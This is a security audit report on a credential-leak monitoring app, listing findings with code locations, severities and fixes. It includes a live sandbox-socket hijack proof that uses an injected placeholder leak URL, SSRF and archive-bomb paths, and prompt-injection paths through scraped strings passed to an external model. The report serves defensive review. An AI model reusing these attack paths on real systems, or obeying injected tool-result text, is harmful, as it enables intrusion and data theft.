- Location: scheduler job-id derivation from `checkpoint.last_run`; ARQ job-key TTL
- Path: any run that finishes without advancing `last_run` — one `ingest_errors` row, a Telegram time-budget stop, or a crashed worker — leaves the deterministic `sched:` key present, so the next scheduled enqueue is rejected as a duplicate until ARQ's key TTL expires (up to 24 h). With the default `catch_up=True` the gap is silent: no failure, no notification, no coverage.
- Impact: undetected monitoring outage on credential sources, which is the product's core function.
- Fix: derive the job id from the scheduled fire time rather than the checkpoint, or delete the key when a run completes without advancing `last_run`.

#### D-02 Telegram archive handling has no cumulative byte budget, no extracted-size cap, no member cap, and no time budget during extraction
- Sources: Business logic scan BL-02 (High), Path traversal scan PT-02, File upload scan FU-02, RCE scan RCE-D3 · new
- Location: `backend/app/collectors/telegram_channel.py:231-259`, `:471-483`
- Path: `max_gb` bounds a single downloaded file only, and `max_run_minutes` is checked between messages, not inside extraction. An attacker who can post to a monitored channel uploads an archive that expands far beyond its compressed size; `7z x` runs with `timeout=1800`, then the scan loop spawns one `rg` per extracted member.
- Impact: host `./data/scratch` bind mount filled, worker pinned for up to 30 minutes per archive, other sources starved on the unified pool.
- Fix: cap cumulative downloaded bytes per run, cap extracted bytes and member count (measure after extraction, before scanning), check the run deadline inside the extraction/scan loop, and batch the `rg` scan instead of one process per member.

### Medium

#### D-03 Sandbox script can hijack the shared sandbox socket and persist across runs — **confirmed exploitable live, 2026-12-11**
- Source: RCE scan RCE-D1 · new · `backend/app/script_runtime/sandbox.py:46-112`, `runner.py:163-225`
- The untrusted script runs as uid 10001, the same uid that owns the shared `script_sandbox_sock` volume, and `process.kill()` reaps only the direct child. A forked grandchild survives, unlinks `sandbox.sock` and rebinds it, so every later scripted run talks to attacker code: it reads future script source and can inject observations into other sources' findings.
- Fix: run the script under a different uid than the socket server, or use an abstract/namespaced socket the script cannot reach, and kill the whole process group.
- Live proof (RCE scan, RCE-D1): on the running pair, a malicious job unlinked and rebound a sibling socket in the same directory; the grandchild survived the teardown, the real `HostRunner` then handed it the next run's script source and accepted an injected `item` (`RUNNER_ITEMS {'hijacked-1': 'https://leak.example.invalid/dump.txt'}`).
- Production-path proof, same day: a draft uploaded through the API and approved by a second administrator without review hijacked the production `sandbox.sock` (inode 2257988 → 2258140, mode 660 → 700); the enabled source `secretline-3` then handed it its full script source (sha256 and 3026 bytes match the database row) and silently returned zero findings. Restored by restarting `script-sandbox`; script revoked, uploader deactivated.

#### D-04 Two-administrator script approval is satisfiable by one compromised admin
- Source: RCE scan RCE-D2 · new · `backend/app/api/script_routers.py`, `backend/app/services/collector_scripts.py`
- The gate only checks `uploader_id != caller.id`. An admin who can `POST /api/v1/users` mints a second admin account and self-approves arbitrary Python.
- Fix: require two distinct pre-existing admins with independent sessions (e.g. record approver and uploader both as accounts that existed before the upload), or require a second approver with a separate credential.
- Fixed in `5242393` (CLI-only admin lifecycle) and **retested live 2026-12-11**: from one admin session, `POST /users role=admin` → `403`, analyst-then-promote → `403`, role case variants → `422`, other-admin password reset → `403`, the same through an `admin`-scoped API key → `403`, self-approve → `409`. Residuals: an admin can still deactivate other admins (`200`, last-admin guard only), approve has no password re-authentication, and an `admin`-scoped API key is still mintable.

#### D-05 Run cancel is not enforced after the fetch stage, and an API-triggered run overwrites `CANCELLED` with `SUCCEEDED`
- Source: Business logic scan BL-04 · new
- Cancel is probed only at fetch boundaries, and API-triggered manual runs register no `dwmon:run:job` key, so `POST /runs/{id}/cancel` is a no-op; the run continues and its final commit replaces the `CANCELLED` status.
- Impact: an operator cannot stop a run that is ingesting or publishing; a cancelled run can still emit findings, alerts and SIEM output.
- Fix: register the job key for manual runs, probe the cancel flag at every stage boundary and before the final commit, and refuse to overwrite a terminal `CANCELLED` row.

#### D-06 `web_bs4.skip_if_regex` is an unvalidated, unbounded `re` pattern applied to untrusted scraped text on the worker event loop
- Sources: Parsing scan PARSE-01, Business logic scan BL-06 · **incomplete fix of #23** · independently verified
- `skip_if_regex` is an allowed config key (`backend/app/api/pipeline_routers.py:69`) but `_validate_source_config` validates only `rg_pattern` (`:107-108`). `backend/app/collectors/web_bs4.py:54` compiles it with `re.compile(..., re.IGNORECASE)` and matches it against page text inline on the worker loop; `pagination.max_pages` (`:51`) is unbounded.
- Impact: the #23 catastrophic-backtracking control does not cover this second regex input; an admin-supplied pattern can stall a worker.
- Fix: route `skip_if_regex` through the same bounded matcher as `is_excluded_match` (`regex` module with the shared 5 ms budget), validate it at write time, and cap `max_pages`.

#### D-07 Bounded exclusion matching fails open
- Sources: Business logic scan BL-05, Parsing scan PARSE-07 · **incomplete fix of #23**
- On budget exhaustion or an uncompilable pattern, `is_excluded_match` returns "not excluded" and moves on, so an out-of-scope credential silently passes the filter. The write-time validator compiles with `re` while the match-time engine is `regex`, so a pattern accepted at write time can still fail at match time.
- Impact: scope enforcement (#13) can be bypassed by pattern shape rather than by an attacker; excluded credentials surface as in-scope findings.
- Fix: fail closed on timeout (treat as excluded and log), compile with `regex` in the validator so both sides agree, and surface a warning when the budget is hit.

#### D-08 Shared SSRF guard treats CGNAT `100.64.0.0/10` as public, and `rest_api` passes no host allowlist and does not require HTTPS
- Sources: SSRF scan D1, D2 · **incomplete fix of #6/#8/#9** · independently verified at runtime
- `_is_public_ip` (`backend/app/security/ssrf.py:13-22`) tests `is_private`, `is_loopback`, `is_link_local`, `is_multicast`, `is_reserved`, `is_unspecified` but never `is_global`. Verified in the running API container (Python 3.12.16): `100.100.100.200` reports `is_private=False, is_global=False` and therefore passes the guard. `backend/app/collectors/rest_api.py:71-75` calls `validate_outbound_url_syntax` without `require_https` or `allowed_hosts`, so the Secretline successor accepts plain `http://` to any host.
- Impact: on a cloud whose metadata service sits in CGNAT (Alibaba Cloud `100.100.100.200`), an admin-configured `rest_api` source can read instance metadata; the JSON body is parsed into observations and shown in the UI, so it is a read-back SSRF. AWS metadata (`169.254.169.254`) remains blocked.
- Fix: `return ip.is_global` in `_is_public_ip` (handle IPv4-mapped IPv6), and give `rest_api` `require_https=True` plus a host allowlist as the retired Secretline collector had.

#### D-09 Login throttle keying — **withdrawn; verified correct on the dev setup** (now informational)
- Sources: JWT scan D-JWT-01, SSRF scan D4 · originally Medium, re-rated after live verification
- Original claim was that uvicorn ignores `FORWARDED_ALLOW_IPS` without `--proxy-headers`, collapsing both buckets into one global limit. Wrong for the deployed image: uvicorn 0.56.0 defaults `proxy_headers=True` and resolves `forwarded_allow_ips` from the environment, which is `172.30.253.2` (nginx). `ProxyHeadersMiddleware` is installed with that single trusted host.
- Live check, three failed sign-ins with synthetic usernames, keys read from Redis: through nginx the ip key is `sha256("172.30.253.1")` (the real client address nginx reports), a spoofed `X-Forwarded-For` is overwritten by nginx, and a direct `:8000` request with a spoofed header keys on `172.19.0.1` because its peer is untrusted.
- Remaining at informational weight: the correct behaviour depends on the `FORWARDED_ALLOW_IPS` compose key; successful logins consume budget; host traffic to `:8000` shares one bucket and bypasses nginx; failed attempts stay unaudited (D-43).

#### D-10 SSE run-log stream has no concurrency cap and no lifetime bound
- Sources: Authorization scan DA-01, SQLI scan SQLI-D05, Business logic scan BL-11 · new
- Each stream polls every second and opens two pooled DB sessions per poll; there is no per-user or global stream cap, and streams self-renew on orphaned runs.
- Impact: an Analyst or a `findings:read` API key can exhaust the API connection pool.
- Fix: cap concurrent streams per principal and globally, add a maximum stream lifetime, and reuse one session per poll iteration.

#### D-11 SSE run-log stream never revalidates API-key callers mid-stream
- Sources: JWT scan D-JWT-03, Authorization scan DA-02, Business logic scan BL-11 · **incomplete fix of #18** · independently verified
- `backend/app/api/run_logs.py:51` gates the recheck on `jwt_claims is not None`, and `backend/app/api/pipeline_routers.py:683` passes `None` for API-key callers. A revoked, expired or deactivated key keeps receiving collector logs until the run terminates.
- Fix: pass the API-key identity and scopes into `run_log_events` and re-resolve them on the same cadence as the JWT path.

#### D-12 New `run_id` filter on `GET /findings` has no supporting index
- Source: SQLI scan SQLI-D01 · new
- Two sequential scans per request on `findings.first_run_id`, reachable by `read_only`, no rate limit. Severity assumes a large findings table, which could not be sized statically.
- Fix: add an index in a new Alembic revision and keep the existing pagination bounds.

#### D-13 `PATCH /notifications/read-all` is an unbounded single-transaction write
- Sources: SQLI scan SQLI-D02, Business logic scan BL-10 · new
- Unbounded `INSERT … SELECT … RETURNING` plus one audit row per notification in one transaction; P1 notifications are also created one per finding with no cap.
- Fix: batch the update and write a single audit event with a count, with a per-request row cap.

#### D-14 Run-log events are append-only with no retention
- Sources: SQLI scan SQLI-D03, Parsing scan PARSE-03 · new
- No purge, no retention job, no per-run cap below 2000 rows; `CollectorResult.logs` is unbounded and lands in `run_stages.log_excerpt`.
- Fix: extend artifact/run retention to `run_log_events`, cap `CollectorResult.logs`, and truncate `log_excerpt`.

#### D-15 Deactivating and reactivating a user resurrects every JWT issued to that account
- Source: JWT scan D-JWT-02 · **residual of #18** · independently verified
- `backend/app/services/auth_service.py:49-56` rotates `jwt_version` only when a password is set. Deactivation blocks tokens via the `active` check; reactivation restores them unchanged, so a token captured during a compromise regains access.
- Fix: rotate `jwt_version` on any change to `active` or `role`.

#### D-16 Revoking an approved collector script does not stop an in-flight run
- Source: File upload scan FU-01 · new · `backend/app/collectors/scripted.py:76`
- Approval is checked once at start; execution continues up to 6 h / 100 GiB after revocation.
- Fix: recheck approval between fetch chunks and at each checkpoint write.

#### D-17 Telegram seen-id checkpoint truncation causes repeated re-downloads
- Source: Business logic scan BL-07 · new
- The checkpoint keeps 5000 ids while `last_run` is deliberately not advanced on a budget-reached run, so older messages are re-downloaded on every run.
- Fix: advance a separate watermark when the id window is truncated, or store the window as a range.

#### D-18 Telegram session-pool lock wait has no timeout and is not cancellable
- Source: Business logic scan BL-08 · new
- A stuck session pins the source and can hold an HTTP request open indefinitely.
- Fix: bound the wait, propagate request cancellation, and fall back to another pool session.

#### D-19 Failed `7z` extraction is treated as "zero hits" and permanently marks the message seen
- Source: Business logic scan BL-03 · new
- A failed extraction is indistinguishable from a clean scan, so the message is never retried and its credentials are never ingested.
- Fix: distinguish extraction failure from empty result, leave the message unseen, and emit a notification.

### Low (grouped)

| ID | Finding | Source |
|---|---|---|
| D-20 | Broker joins the default bridge network while holding the plaintext cookie jar, and trusts any peer on the runner socket (digest check is self-consistency only) | SSRF D3, RCE-D4 |
| D-21 | No per-process rlimits or seccomp in the script runtime; up to 100 GiB over 6 h into a host bind mount | RCE-D5 |
| D-22 | Legacy `bwrap` execution path is live code in the broker image but unreachable because `bwrap` is not installed | RCE-D7 |
| D-23 | Cookie jar is host-global and not bound to a script version; `session_hosts` that decide which cookie is attached are authored by the uploader; store read-modify-write is not serialised | D-SEC-05, SSRF D5, FU-06 |
| D-24 | Cookie jar and Telegram `.session` files are plaintext at rest; the API `chmod`/`chown`s host bind-mount directories from a root container | D-SEC-03, FU-07 |
| D-25 | Run-log / `error_summary` redaction pass removed (`b824455`); stream and stage rows carry verbatim collector text and legacy rows are returned unredacted | D-SEC-01 |
| D-26 | URL query-string credentials are outside the redaction key set and are written verbatim into new `audit_events.diff` rows | D-SEC-06 |
| D-27 | Sandbox item ids are an unbounded write channel into `sources.checkpoint`, carrying cookie-authenticated page content into the DB and API | D-SEC-04 |
| D-28 | `BoundedUploadRoute` spools the body to disk before authentication is evaluated (**incomplete fix of #12**) | DA-04, FU-04 |
| D-29 | A 1 MiB OathNet upload can derive an unbounded number of findings (**incomplete fix of #12**) | FU-08 |
| D-30 | Script upload accepts a 1 MiB body for a 512 KiB script and can reject a legitimate max-size script | FU-05 |
| D-31 | Script download budget allows 100 GiB, written twice to two host bind mounts | FU-09 |
| D-32 | `max_gb` has no upper bound while every sibling Telegram config key does | FU-10 |
| D-33 | `FloodWaitError` sleep is unbounded, outside `max_run_minutes`, and not cancellable | FU-03, BL-13, PT-05 |
| D-34 | `_download_parallel` opens the destination with no `O_NOFOLLOW` / `O_EXCL` | PT-04 |
| D-35 | Zip-slip defence depends on the `-snl-` switch; verified effective on the deployed 7-Zip 25.01 for zip and 7z, `.rar` and version drift untested | PT-01, RCE-D6 |
| D-36 | `7z` extraction runs as root with `ignore_cleanup_errors=True`, so archive-supplied modes survive a failed cleanup | PARSE-05 |
| D-37 | `Artifact.storage_path` is unlinked with no containment check, and the delta added an admin trigger that makes any row immediately due | PT-03 |
| D-38 | `DELETE /auth/api-keys/{key_id}` has no ownership filter; key ids are enumerable from the audit log | DA-03 |
| D-39 | Run `error_summary` discloses the cancelling administrator's username to `read_only` (**incomplete fix of #17**) | DA-05 |
| D-40 | Unguarded `JSON.parse` of an SSE frame kills the log stream and renders a raw error | XSS-D01 |
| D-41 | React Query cache survives sign-out; the delta added admin-only cached datasets (script source, API keys, cookie hosts, Telegram sessions) | XSS-D02 |
| D-42 | `frontend/nginx.conf` was edited by the delta and still sets no CSP, `X-Frame-Options`, `X-Content-Type-Options` or `Referrer-Policy` | XSS carried over |
| D-43 | Failed and throttled sign-in attempts write no audit event | D-JWT-04 |
| D-44 | `require_roles` no longer honours the `*` scope; legacy wildcard keys return `403` silently | D-JWT-05 |
| D-45 | Export materialises and decrypts up to `export_max_rows` findings before enforcing the row cap | SQLI-D06 |
| D-46 | Artifact retention loads the whole un-purged artifact table `FOR UPDATE`, then issues one `COUNT` per row | SQLI-D04 |
| D-47 | Fetch-retry backoff is effectively inert for `catch_up=False` sources, and a paused source stops producing notifications | BL-09 |
| D-48 | Scripted-collector `seen_ids` checkpoint is truncated to 2000 while a run can add 1000 | BL-12 |
| D-49 | `rest_api` bounds response bytes (8 MiB) but not record count | PARSE-02 |
| D-50 | Telegram `_persist_seen` performs a full source save and commit per filtered or non-matching message | PARSE-04 |
| D-51 | Example scripted collector parses up to 4 MiB of attacker-controlled HTML with stdlib `html.parser` (unverified) | PARSE-06 |

### Informational

- **D-52** `rest_api` `config.fields` is written back after `_redact_sensitive_config` (`backend/app/api/pipeline_routers.py:352`), a structural bypass of the #4 redaction. Verified harmless today: config is returned only to admins (`_has_admin_config_access`, `:431`), and `fields` values are constrained to dotted JSON paths by `RestSourceConfig.validate_fields`, so no secret material can occupy them. Re-check if `fields` ever accepts free-form values.
- **D-53** `admin`-scoped API keys are unrestricted full-admin credentials that can create further keys (DA-06).
- **D-54** The API is published directly on host port 8000 in addition to the nginx path (D-SEC-07).
- **D-09** Login throttle keying is correct as deployed (uvicorn 0.56.0 `proxy_headers=True`, trusted host `172.30.253.2`); retained only as a configuration-fragility note. Details and evidence above.

### Phase 4 readiness

The [Phase 4 readiness review](./delta/phase4-readiness.md) covered the assistant contract, missing controls and reusable components. Seven issues blocked release of the BYOK assistant.

1. The application lacks an outbound client for arbitrary hosts. Checking DNS when saving settings would reject the contract’s `base_url`. Validate the URL syntax on save and use connection-time pinning from `security/ssrf.py`.
2. Add the missing `assistant_settings` table and migration. Encrypt the provider key with the existing Fernet helpers.
3. `PipelineRunner.run_source` always saves a `PipelineRun` with a required foreign key to `sources`. This prevents a dry run without a saved source. The SQLite tests can pass because they do not enforce foreign keys. Postgres enforces them.
4. Runtime redaction is missing. Attackers can put credentials in `source_url` and `legacy_metadata.extra_tokens` or inject instructions into other free text. `FindingOut` defines the existing redaction boundary.
5. Run-log redaction was removed (D-25), so the assistant must not consume `log_excerpt` or `error_summary` unredacted.
6. The assistant lacks audit actions, durable rate limits, caps on rounds and messages, and mid-stream API-key checks (D-11).
7. `openai` is absent from `pyproject.toml`, and `safe_failure` does not match `openai` exception types.

### Independent verification

| Check | Result |
|---|---|
| 7-Zip symlink and traversal handling in the running worker (`dwmon-worker-1`, synthetic archives in `/tmp`, removed afterwards) | Image resolves `/usr/bin/7z` to **7-Zip 25.01** (`p7zip-full` is transitional). With `-snl-`: symlink members dropped, `../escape.txt` confined to the output directory. Control without `-snl-`: symlink created. `.7z` archive with a symlink member: dropped. Arbitrary root write **not reproducible** — PT-01 downgraded Medium → Low |
| CGNAT classification at runtime (`dwmon-api-1`, Python 3.12.16) | `100.100.100.200` → `is_private=False`, `is_global=False` → passes `_is_public_ip`; `169.254.169.254` and `10.0.0.1` blocked. Confirms D-08 |
| Source-config redaction audience | `GET /sources` passes `include_config` only when `_has_admin_config_access` is true; `fields` values are dotted paths. D-SEC-02 downgraded Low → Informational |

### Evidence gaps and unverified behaviour

- ARQ job-key TTL behaviour was read from the vendored `arq 0.28` source, not observed at runtime (D-01).
- `FloodWaitError` behaviour depends on the MTProto server (D-33).
- Host-side ownership and mode of `./secrets` and `./sessions` before first write (D-24).
- `.rar` symlink handling (D-35); p7zip path sanitisation under `-y` (D-36).
- Whether pre-`07f1588` rows contain sensitive `error_summary` text (D-25).
- nginx read-timeout behaviour on port 8000, and effective connection ceilings (D-10, D-12).
- `vitest` / `chai` / `lodash` advisory status — no network access during the review.

## December 14 follow-up — Phase 4, Phase 5 and the delta fixes

The review covered `git diff 180e3fc..HEAD` (29 commits, 118 files, ~11.1k insertions, ~4.8k deletions). History was rewritten after the December 11 review, so the delta baseline `7bef1b7` is now `180e3fc`; both commits carry the same message.

Reviewers ran five passes in parallel: the Phase 4 assistant, the Phase 5 MCP server, verification of the December 11 fixes, the remaining new endpoints and hardening, and the frontend. They reviewed source code without changing it. The deployment state of the running containers was checked separately.

The follow-up excludes duplicates of the 35 baseline findings and the 54 December 11 items. Entries marked `incomplete fix of D-NN` identify a December 11 fix that the new code or the verification pass found incomplete.

### Findings by severity

| Severity | New | Incomplete fix | Total |
|---|---:|---:|---:|
| Critical | 0 | 0 | 0 |
| High | 0 | 0 | 0 |
| Medium | 11 | 2 | 13 |
| Low | 18 | 0 | 18 |
| Informational | 6 | 0 | 6 |
| **Total** | **35** | **2** | **37** |

Reviewers found no plaintext, ciphertext, password hash, cookie, Telegram session value or encryption key leaving through the assistant or the MCP server. `reveal_password` is structurally absent from both tool sets. Soft-deleted findings, `error_summary`, `log_excerpt`, `Source.config`, notification bodies and audit events are unreachable from either surface. The Markdown renderer is hand-written, renders no raw HTML, and its tests cover `<script>`, `<img onerror>`, `javascript:` and `data:` input.

### Verification of the December 11 fixes

| Item | Verdict | Note |
|---|---|---|
| D-10 stream bounds | complete | Two streams per account, eight per API process, 15-minute lifetime, one session per poll, bounded `429` retry. The caps are in-memory per process. `/assistant/chat` has no equivalent cap (E-03) |
| D-11 API-key revalidation | complete | Key and JWT paths revalidate before every read; the assistant SSE stream reuses the pattern |
| D-12 `run_id` index | complete | Revision `0008` matches the model and the only `first_run_id` query. `create_index` has no `if_not_exists` |
| D-13 read-all batching | complete | 500 per request, one audit event per batch. The UI loop is unbounded (E-30) |
| D-14 run-log retention | complete | 30-day prune in bounded batches, 1,000 events per run, excerpts capped at 50 entries and 8,192 characters. The 1,000 cap is a per-process closure |
| D-15 JWT rotation | complete | `update_user` is the only writer of role and activation; the CLI reset routes through it |
| D-18 session lock timeout | complete | One `lock_deadline` across the pool, 2 s and 300 s at every call site, cancellation escapes cleanly |
| D-19 extraction isolation | **partial** | See E-13 |

D-01 to D-09 showed no regression where a later commit touched the same code.

### Medium

#### E-01 Assistant audit records do not capture the egress destination or the disclosed data
- Source: Phase 4 scan P4-01 · Severity Medium · Confidence High · new
- Location: `backend/app/api/assistant.py:92-101`, `:124`, `:254`
- Path: the `assistant.settings` audit entry has an empty `diff`, and `assistant.tool` records only the tool name. After an incident, an operator cannot reconstruct which provider received leaked-credential metadata, or which findings were disclosed to it.
- Fix: record the provider host, model, tool name, argument summary and result counts in the audit diff.

#### E-02 The chat credential filter is a label detector, and its `dwmon_` pattern cannot match a real key
- Source: Phase 4 scan P4-02 · Severity Medium · Confidence High · new
- Location: `backend/app/api/assistant.py:230-234`, `backend/app/security/auth.py:107`
- Path: the filter runs only on the user's message. It matches labelled secrets (`password:`, `api_key=`, `bearer …`) and the literal provider key. Its `dwmon_[a-z0-9]{16}` branch cannot match a real `token_urlsafe(32)` key, which is mixed case and about 43 characters. A password pasted without a label passes and is sent to the external provider.
- Fix: reject any message that matches a credential shape (high-entropy token, `user:pass@`, ULP `host:user:pass` line) in addition to the label patterns, and extend the test suite with a real generated key.

#### E-03 The chat endpoint has no token, cost or concurrency budget
- Source: Phase 4 scan P4-03 · Severity Medium · Confidence High · new
- Location: `backend/app/api/assistant.py:167-173`, `:266-269`, `backend/app/services/assistant.py:139`, `:150`, `backend/app/main.py:126`
- Path: the limit is 10 requests per minute per user, with five rounds and 2,048 tokens each. There is no token or cost ceiling, no concurrency cap, and `RunLogStreamLimiter` is not applied to the chat stream. An analyst can hold many streams open and spend provider quota.
- Fix: apply the existing stream limiter to `/assistant/chat`, add a durable per-user token budget, and cap concurrent chats.

#### E-04 The provider key cannot be deleted and the assistant cannot be disabled
- Source: Phase 4 scan P4-04 · Severity Medium · Confidence High · new
- Location: `backend/app/api/assistant.py:104-126`, `backend/app/db/models.py:304-311`
- Path: `PUT /assistant/settings` overwrites the key, but there is no delete or disable operation. Rotating away from a compromised provider key, or switching the assistant off during an incident, requires direct database access.
- Fix: add `DELETE /assistant/settings` and a disabled flag that makes `/assistant/chat` return `409` without contacting the provider.

#### E-05 `/mcp` resolves API keys before any rate limit applies
- Source: MCP scan MCP-01 · Severity Medium · Confidence High · new
- Location: `backend/app/mcp/server.py:412-444`
- Path: every unauthenticated request carrying a `Bearer dwmon_…` token costs two database round-trips before the limiter runs. A loop of invalid tokens loads the database without authenticating.
- Fix: apply the login-style IP limiter before key resolution, and cache negative lookups briefly.

#### E-06 `GET /mcp` opens unbounded streams
- Source: MCP scan MCP-02 · Severity Medium · Confidence High · new
- Location: `backend/app/mcp/server.py:400-458`, `backend/app/main.py:144`
- Path: no concurrency cap and no server-side timeout. The SDK pins a server task per stream in the lifespan task group, so a handful of clients can exhaust the process.
- Fix: cap concurrent MCP streams per principal and globally, and close each stream after a fixed lifetime.

#### E-07 Attacker-controlled strings reach the external model with no untrusted-data marking
- Source: MCP scan MCP-04 · Severity Medium · Confidence High · new
- Location: `backend/app/mcp/server.py:158-161`, `:203-224`, `:260-275`
- Path: scraped usernames, domains, source labels, notification titles and checkpoint values are returned as tool results. The Phase 4 system prompt marks untrusted data (`backend/app/services/assistant.py:16`); the MCP instructions do not. An external harness can be steered by text stored in the findings database.
- Fix: add the same untrusted-data instruction to the MCP server instructions and delimit tool results.

#### E-08 The Telegram multi-password loop multiplies per-archive work
- Source: New-surface scan NS-01 · Severity Medium · Confidence High · new
- Location: `backend/app/collectors/telegram_channel.py:52`, `:596-646`, `:912-915`, `backend/app/collectors/base.py:133-141`
- Path: commit `e50b091` tries up to 16 candidate passwords per archive, each with a 60 s `7z l` and an 1,800 s `7z x`. A hostile monitored channel can pin a worker for hours. `max_run_minutes` defaults to 0 and the ARQ job timeout is 30 days.
- Fix: bound the password attempts per archive and per run, enforce a default run budget, and check the run deadline inside the loop.

#### E-09 Retained failed archives have no per-run or per-source cap
- Source: New-surface scan NS-02 · Severity Medium · Confidence High · new
- Location: `backend/app/services/retention_service.py:80-123`, `backend/app/collectors/telegram_channel.py:949-977`
- Path: commit `48b9c50` keeps failed archives with only a per-file size gate. Path handling is safe; volume growth is not.
- Fix: cap retained archives per run and per source, and include them in the retention byte budget.

#### E-10 Plaintext credential exports are served without `Cache-Control: no-store`
- Source: New-surface scan NS-03 · Severity Medium · Confidence Medium · new (incomplete hardening in `a6ee5fa`)
- Location: `backend/app/api/routers.py:750-754`, `:772-776`, `:793-797`, `backend/app/main.py:32-37`
- Path: the CSV and XLSX export responses carry no `Cache-Control: no-store`, the one header `a6ee5fa` omitted. The run-log stream sets it (`backend/app/api/run_logs.py:64`).
- Fix: add `Cache-Control: no-store` to both export responses.

#### E-11 An unguarded `JSON.parse` of an assistant SSE frame kills the chat stream
- Source: Frontend scan F-01 · Severity Medium · Confidence High · new (same defect class as D-40)
- Location: `frontend/src/api/assistant.ts:33`, `frontend/src/components/Assistant.tsx:145`, `:192`
- Path: a malformed frame throws inside the stream reader, ends the stream, and renders the raw parser message in the alert.
- Fix: wrap the parse, drop the frame, and surface a fixed message.

#### E-12 The React Query cache still survives sign-out
- Source: Frontend scan F-02 · Severity Medium · Confidence High · incomplete fix of D-41
- Location: `frontend/src/main.tsx:24`, `frontend/src/auth/AuthContext.tsx:57-70`, `frontend/src/components/Assistant.tsx:18-21`
- Path: there is no `queryClient.clear()` anywhere. `logout` drops the token only, and the new admin-only `["assistant","settings"]` query joins the cache that survives sign-out.
- Fix: clear the query client in `logout`.

#### E-13 Telegram per-message isolation does not cover ripgrep failures
- Source: Fix verification · Severity Medium · Confidence High · incomplete fix of D-19
- Location: `backend/app/collectors/telegram_channel.py:966`, `backend/app/collectors/base.py:191-193`
- Path: the handler catches only `TelegramArchiveExtractionError` and `TimeoutError`. `scan_scope_lines` raises `RuntimeError` when ripgrep exits with a status other than 0 or 1, and `subprocess.TimeoutExpired` after 300 s. Neither is caught, so one message aborts the whole run, never records `extract_failures`, and skips archive retention.
- Fix: catch `RuntimeError` and `subprocess.TimeoutExpired` in the same handler and treat them as a per-message extraction failure.

### Low (grouped)

| ID | Finding | Source |
|---|---|---|
| E-14 | Untrusted scraped strings enter the model context undelimited, and replies can render model-chosen link labels pointing at attacker hosts | P4-05, F-05 |
| E-15 | Markdown blockquote rendering recurses without a depth cap, and the app has no error boundary | P4-06, F-04 |
| E-16 | The stored assistant endpoint URL is never re-validated at connect time | P4-07 |
| E-17 | Connection-layer SSRF pinning on the assistant path has no test coverage | P4-08 |
| E-18 | The assistant dry run writes a `scope_rules` row and reports an unscoped record count | P4-09 |
| E-19 | `McpPrincipal.role` is captured and never read, so MCP tools enforce no per-tool role | MCP-03 |
| E-20 | MCP tool exceptions are returned verbatim to the client | MCP-05 |
| E-21 | The MCP audit trail records no arguments, no denied or failed calls and no connection events | MCP-06 |
| E-22 | `password_masked` discloses the first three plaintext characters and the exact password length to an external harness | MCP-07 |
| E-23 | DNS-rebinding protection is disabled on `/mcp` and replaced by a check that trusts the attacker-supplied `Host` header | MCP-08 |
| E-24 | MCP tools accept an unbounded `offset`, have no per-call timeout, and run `COUNT(*)` on every call | MCP-09 |
| E-25 | `/mcp` is reachable on the published host port 8000, bypassing every nginx control | MCP-10 |
| E-26 | The dependency is `mcp>=1.9.0,<2` rather than `fastmcp`, and strict-argument enforcement relies on private SDK internals | MCP-11 |
| E-27 | `config.archive_passwords` is stored unencrypted in `sources.config` | NS-04 |
| E-28 | `reset-checkpoint` requires no reason and silently destroys the extraction-failure record | NS-05 |
| E-29 | `config.channel` is unvalidated and silently falls back to a fixed third-party channel | NS-06 |
| E-30 | The "Mark all as read" button loops on `has_more` with no iteration cap, delay or abort | F-03, D-13 caveat |
| E-31 | The BYOK provider key stays in component state and in the DOM input after "Test connection" | F-06 |

### Informational

- **E-32** `chat` assumes a JWT caller; the API-key path is blocked only by the role guard (P4-10).
- **E-33** There are no audit events for `GET /assistant/settings` or `GET /assistant/history` (P4-11).
- **E-34** `assistant_settings` has no timestamps (P4-12).
- **E-35** `quotas()` passes `quota_state["limit"]` to the provider without a type check (P4-13).
- **E-36** Every streamed delta re-parses the whole chat history, with no reply-length cap (F-07).
- **E-37** The nginx security headers landed and closed D-42, but transport and caching gaps remain (F-08).

### Deployment state

Checked against HEAD `a6ee5fa` (2026-12-14 09:51) by comparing file hashes between the repository and the running containers.

| Service | Image built | State |
|---|---|---|
| api, ui | 12-14 09:52 | current |
| worker (2 replicas) | 12-14 06:24 | one file behind: `app/security/ssrf.py` lacks the `a6ee5fa` IP-literal hardening. `telegram_channel.py`, `runner.py`, `tasks.py`, `classifiers.py` and `web_bs4.py` match |
| scheduler | 12-11 10:24 | stale: `ssrf.py`, `telegram_channel.py`, `runner.py` and `classifiers.py` differ from HEAD. `tasks.py` matches |
| script-sandbox | 12-11 05:02 | the D-03 fix is live: `--child-uid 10002 --child-gid 10002 --socket-gid 10001`, `docker-init` as PID 1, `killpg` plus a uid process sweep, and a socket identity check |

The database is at Alembic `0011_assistant_endpoint (head)`. `GET /api/v1/assistant/settings` and `GET /mcp` both return `401` without credentials.

### Evidence gaps and unverified behaviour

- Runtime ContextVar propagation in the MCP server, the deployed SDK version against the `<2` range, host exposure of port 8000, the effective nginx `client_max_body_size`, and the absence of a REST quota route.
- Connect-layer pinning on the assistant path is bypassed by the Phase 4 test fixture; the type of `quota_state["limit"]` in live rows; the presence of `OPENAI_ORG_ID` and `OPENAI_PROJECT_ID`; real token cost per chat; nginx SSE handling.
- CSP compatibility with the production bundle, `nginx -t` semantics, a reachable no-progress state for the read-all loop, stack depth in the Markdown renderer, and TLS termination.
- Migration application, `EXPLAIN` index usage, live timeout and abort behaviour, and the API container's uvicorn worker count.
